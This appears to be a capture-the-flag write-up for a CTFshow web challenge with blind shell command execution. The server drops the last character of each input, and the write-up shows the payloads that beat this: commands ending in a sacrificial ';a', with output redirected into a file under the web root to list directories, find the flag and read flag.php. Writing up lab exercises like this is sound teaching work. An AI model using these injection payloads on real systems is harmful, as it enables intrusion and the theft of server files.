# CTFshow - Shell Code Executor (Blind Command Execution)

## Challenge Info

| Item | Detail |
|------|--------|
| Platform | CTFshow |
| Category | Web |
| Difficulty | Easy-Medium |

## Reconnaissance

Visiting the challenge URL, we are presented with a page titled **"CTFshow Shell Code Executor"** — a simple form with a textarea to enter shell code and an "Execute Code" button.

Submitting `whoami` returns `execute success!` but **no command output** is displayed. This indicates **blind command execution**.

## Key Observation: Input Truncation

By examining the reflected input in the textarea after submission, a critical behavior was discovered:

| Input | Reflected in textarea |
|-------|-----------------------|
| `whoami` (6 chars) | `whoam` (5 chars) |
| `ls` (2 chars) | `l` (1 char) |
| `id` (2 chars) | `i` (1 char) |

**The server strips the last character of the input before execution.**

## Exploitation Strategy

Two problems to solve:

1. **No output** — Redirect command output to a web-accessible file
2. **Last character truncated** — Append a disposable character at the end

### Step 1: List Root Directory

Command crafted with a trailing sacrificial character `a` after a semicolon separator:

```
ls />/var/www/html/1.txt;a
```

After truncation, the server executes:

```
ls />/var/www/html/1.txt;
```

Fetching `/1.txt` returns:

```
bin
boot
dev
etc
home
lib
lib64
media
mnt
opt
proc
root
run
sbin
srv
sys
tmp
usr
var
```

### Step 2: Locate the Flag

```
find / -name flag* >/var/www/html/1.txt; echo
```

After truncation (`echo` → `ech`, harmless):

Result in `/1.txt`:

```
/var/www/html/flag.php
```

### Step 3: Read the Flag

```
cat /var/www/html/flag.php>/var/www/html/1.txt;a
```

After truncation, executes:

```
cat /var/www/html/flag.php>/var/www/html/1.txt;
```

Result in `/1.txt`:

```php
<?php

$flag = "CTF{reverse_shell_use_nc}";
```

## Flag

```
CTF{reverse_shell_use_nc}
```

## Takeaways

- **Blind command execution**: When no output is returned, redirect results to a file under the web root (`/var/www/html/`) and fetch it via HTTP.
- **Input manipulation**: Always test for input transformations (truncation, filtering, encoding). In this case, appending a sacrificial trailing character (e.g., `;a`) compensated for the last-character truncation.
- **Chained commands**: Using `;` to chain a dummy command after the payload ensures the meaningful part survives truncation intact.
